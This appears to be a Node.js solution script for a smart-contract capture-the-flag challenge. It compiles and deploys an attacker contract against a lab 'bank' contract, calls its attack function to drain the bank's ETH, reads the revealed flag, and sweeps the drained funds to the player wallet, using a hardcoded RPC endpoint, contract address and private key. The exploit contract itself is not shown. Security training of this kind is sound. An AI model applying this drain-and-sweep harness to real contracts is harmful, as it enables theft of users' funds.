
const fs = require("fs");
const path = require("path");
const solc = require("solc");
const { ethers } = require("ethers");

const URL = "http://xebec.cylabacademy.net:32354";
const BANK = "0x6Fd09d4d9795a3e07EdDBD9a82c882B46a5A6deF";
const PK = "0xfcf0364c02acd60bdf4cc8c3e8790e881cf69a31fae1b81e4c05eb5e850b936f";
const DEPOSIT = ethers.parseEther("1"); // D

function compile() {
  const src = fs.readFileSync(path.join(__dirname, "Attacker.sol"), "utf8");
  const input = {
    language: "Solidity",
    sources: { "Attacker.sol": { content: src } },
    settings: {
      optimizer: { enabled: true, runs: 200 },
      outputSelection: { "*": { "*": ["abi", "evm.bytecode.object"] } },
    },
  };
  const out = JSON.parse(solc.compile(JSON.stringify(input)));
  if (out.errors) {
    const fatal = out.errors.filter((e) => e.severity === "error");
    for (const e of out.errors) console.log(e.formattedMessage);
    if (fatal.length) throw new Error("compile failed");
  }
  const c = out.contracts["Attacker.sol"]["Attacker"];
  return { abi: c.abi, bytecode: "0x" + c.evm.bytecode.object };
}

async function main() {
  const provider = new ethers.JsonRpcProvider(URL);
  const net = await provider.getNetwork();
  const wallet = new ethers.Wallet(PK, provider);
  console.log("chainId        ", net.chainId.toString());
  console.log("player         ", wallet.address);

  const bankAbi = [
    "function balances(address) view returns (uint256)",
    "function revealed() view returns (bool)",
    "function getFlag() view returns (string)",
    "event FlagRevealed(string flag)",
  ];
  const bank = new ethers.Contract(BANK, bankAbi, provider);

  const before = await provider.getBalance(BANK);
  console.log("bank before    ", ethers.formatEther(before), "ETH");

  const { abi, bytecode } = compile();
  const factory = new ethers.ContractFactory(abi, bytecode, wallet);
  console.log("deploying attacker...");
  const atk = await factory.deploy(BANK);
  await atk.waitForDeployment();
  const atkAddr = await atk.getAddress();
  console.log("attacker       ", atkAddr);

  console.log("calling attack{value: 1 ETH}...");
  const tx = await atk.attack({ value: DEPOSIT });
  const rcpt = await tx.wait();
  console.log("attack tx      ", rcpt.hash, "status", rcpt.status);

  const after = await provider.getBalance(BANK);
  console.log("bank after     ", ethers.formatEther(after), "ETH");
  console.log("revealed       ", await bank.revealed());

  // Parse FlagRevealed from the attack receipt logs.
  const iface = new ethers.Interface(bankAbi);
  for (const log of rcpt.logs) {
    try {
      const p = iface.parseLog(log);
      if (p && p.name === "FlagRevealed") {
        console.log("FLAG (event)   ", p.args.flag);
      }
    } catch (_) { }
  }

  try {
    const flag = await bank.getFlag();
    console.log("FLAG (getFlag) ", flag);
  } catch (e) {
    console.log("getFlag failed:", e.shortMessage || e.message);
  }

  // Recover drained ETH to the player EOA (optional hygiene).
  try {
    const sweepTx = await atk.sweep();
    await sweepTx.wait();
    console.log("swept drained funds -> player");
    console.log("player balance ", ethers.formatEther(await provider.getBalance(wallet.address)), "ETH");
  } catch (e) {
    console.log("sweep skipped:", e.shortMessage || e.message);
  }
}

main().catch((e) => {
  console.error(e);
  process.exit(1);
});
